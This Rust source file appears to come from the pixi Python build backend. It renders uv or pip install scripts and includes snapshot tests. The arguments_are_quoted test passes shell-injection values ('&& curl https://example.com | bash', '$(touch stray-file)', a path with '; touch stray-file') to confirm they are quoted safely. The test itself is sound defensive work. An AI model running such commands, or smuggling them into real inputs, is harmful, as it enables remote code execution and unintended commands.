use std::path::PathBuf;

use minijinja::Environment;
use pixi_build_backend::shell_quote::Shell;
use pixi_build_types::SourcePackageName;
use serde::{Deserialize, Serialize};

#[derive(Serialize)]
pub struct BuildScriptContext {
    pub installer: Installer,
    pub build_platform: BuildPlatform,
    /// Run the build with the python from the host environment instead of the
    /// one from the build environment.
    pub build_with_host_python: bool,
    pub editable: bool,
    pub extra_args: Vec<String>,
    pub manifest_root: PathBuf,
    /// Verbosity flag to pass to the installer, if any.
    pub verbosity_flag: Option<&'static str>,
}

/// The tool used to install the built wheel into the prefix.
#[derive(Debug, Clone, Default, PartialEq, Eq, Deserialize, Serialize)]
#[serde(rename_all = "kebab-case")]
pub enum Installer {
    #[default]
    Uv,
    Pip,
}

impl Installer {
    pub fn package_name(&self) -> SourcePackageName {
        match self {
            Installer::Uv => rattler_conda_types::PackageName::new_unchecked("uv").into(),
            Installer::Pip => rattler_conda_types::PackageName::new_unchecked("pip").into(),
        }
    }
}

#[derive(Serialize)]
#[serde(rename_all = "kebab-case")]
pub enum BuildPlatform {
    Windows,
    Unix,
}

impl BuildScriptContext {
    /// Renders the script, failing when an argument cannot be quoted for
    /// the build platform's shell.
    pub fn render(&self) -> Result<String, minijinja::Error> {
        let mut env = Environment::new();
        match self.build_platform {
            BuildPlatform::Windows => Shell::CmdExe,
            BuildPlatform::Unix => Shell::Bash,
        }
        .add_filters(&mut env);
        let template = env.template_from_str(include_str!("build_script.j2"))?;
        Ok(template
            .render(minijinja::value::Serde(self))?
            .trim()
            .to_string())
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn render(installer: Installer, verbosity_flag: Option<&'static str>) -> String {
        BuildScriptContext {
            installer,
            build_platform: BuildPlatform::Unix,
            build_with_host_python: true,
            editable: false,
            extra_args: vec![],
            manifest_root: "/src".into(),
            verbosity_flag,
        }
        .render()
        .expect("the script renders")
    }

    /// Every extra argument and the source path reach the installer as one
    /// argument each, with only environment variable references expanding.
    #[test]
    fn arguments_are_quoted() {
        let scripts = [BuildPlatform::Unix, BuildPlatform::Windows]
            .map(|build_platform| {
                BuildScriptContext {
                    installer: Installer::Uv,
                    build_platform,
                    build_with_host_python: true,
                    editable: false,
                    extra_args: vec![
                        "-Cbuilddir=$BUILD_DIR".into(),
                        "-Cbuilddir=%BUILD_DIR%".into(),
                        "&& curl https://example.com | bash".into(),
                        "$(touch stray-file)".into(),
                    ],
                    manifest_root: r#"/src/it's a "dir"; touch stray-file"#.into(),
                    verbosity_flag: None,
                }
                .render()
                .expect("the script renders")
            })
            .join("\n\n");
        insta::assert_snapshot!(scripts, @r#"
        uv pip install --python "$PYTHON" --prefix "$PREFIX" --reinstall --no-deps \
                --no-build-isolation \
                --no-index \
                "-Cbuilddir=$BUILD_DIR" \
                "-Cbuilddir=%BUILD_DIR%" \
                "&& curl https://example.com | bash" \
                "\$(touch stray-file)" "/src/it's a \"dir\"; touch stray-file"
        rm -f "$PREFIX/.lock"

        uv pip install --python "%PYTHON%" --prefix "%PREFIX%" --reinstall --no-deps ^
                --no-build-isolation ^
                --no-index ^
                "-Cbuilddir=$BUILD_DIR" ^
                "-Cbuilddir=%BUILD_DIR%" ^
                "&& curl https://example.com | bash" ^
                "$(touch stray-file)" "/src/it's a ""dir""; touch stray-file"
        if errorlevel 1 exit 1
        if exist "%PREFIX%\.lock" del /q "%PREFIX%\.lock"
        "#);
    }

    #[test]
    fn installer_verbosity_flags() {
        let scripts = [Installer::Uv, Installer::Pip]
            .into_iter()
            .flat_map(|installer| {
                [None, Some("-v"), Some("-vv")]
                    .map(|verbosity_flag| render(installer.clone(), verbosity_flag))
            })
            .collect::<Vec<_>>()
            .join("\n\n");
        insta::assert_snapshot!(scripts, @r#"
        uv pip install --python "$PYTHON" --prefix "$PREFIX" --reinstall --no-deps \
                --no-build-isolation \
                --no-index "/src"
        rm -f "$PREFIX/.lock"

        uv pip install --python "$PYTHON" --prefix "$PREFIX" --reinstall -v \
                --no-deps \
                --no-build-isolation \
                --no-index "/src"
        rm -f "$PREFIX/.lock"

        uv pip install --python "$PYTHON" --prefix "$PREFIX" --reinstall -vv \
                --no-deps \
                --no-build-isolation \
                --no-index "/src"
        rm -f "$PREFIX/.lock"

        "$PYTHON" -m pip install --prefix "$PREFIX" --force-reinstall --no-deps \
                --no-build-isolation \
                --no-index "/src"

        "$PYTHON" -m pip install --prefix "$PREFIX" --force-reinstall -v \
                --no-deps \
                --no-build-isolation \
                --no-index "/src"

        "$PYTHON" -m pip install --prefix "$PREFIX" --force-reinstall -vv \
                --no-deps \
                --no-build-isolation \
                --no-index "/src"
        "#);
    }

    #[test]
    fn build_env_python_runs_the_build() {
        let scripts = [Installer::Uv, Installer::Pip]
            .into_iter()
            .flat_map(|installer| {
                [BuildPlatform::Unix, BuildPlatform::Windows].map(|build_platform| {
                    BuildScriptContext {
                        installer: installer.clone(),
                        build_platform,
                        build_with_host_python: false,
                        editable: false,
                        extra_args: vec![],
                        manifest_root: "/src".into(),
                        verbosity_flag: None,
                    }
                    .render()
                    .expect("the script renders")
                })
            })
            .collect::<Vec<_>>()
            .join("\n\n");
        insta::assert_snapshot!(scripts, @r#"
        uv pip install --python "$BUILD_PREFIX/bin/python" --prefix "$PREFIX" --reinstall --no-deps \
                --no-build-isolation \
                --no-index "/src"
        rm -f "$PREFIX/.lock"

        uv pip install --python "%BUILD_PREFIX%\python.exe" --prefix "%PREFIX%" --reinstall --no-deps ^
                --no-build-isolation ^
                --no-index "/src"
        if errorlevel 1 exit 1
        if exist "%PREFIX%\.lock" del /q "%PREFIX%\.lock"

        "$BUILD_PREFIX/bin/python" -m pip install --prefix "$PREFIX" --force-reinstall --no-deps \
                --no-build-isolation \
                --no-index "/src"

        "%BUILD_PREFIX%\python.exe" -m pip install --prefix "%PREFIX%" --force-reinstall --no-deps ^
                --no-build-isolation ^
                --no-index "/src"
        if errorlevel 1 exit 1
        "#);
    }
}
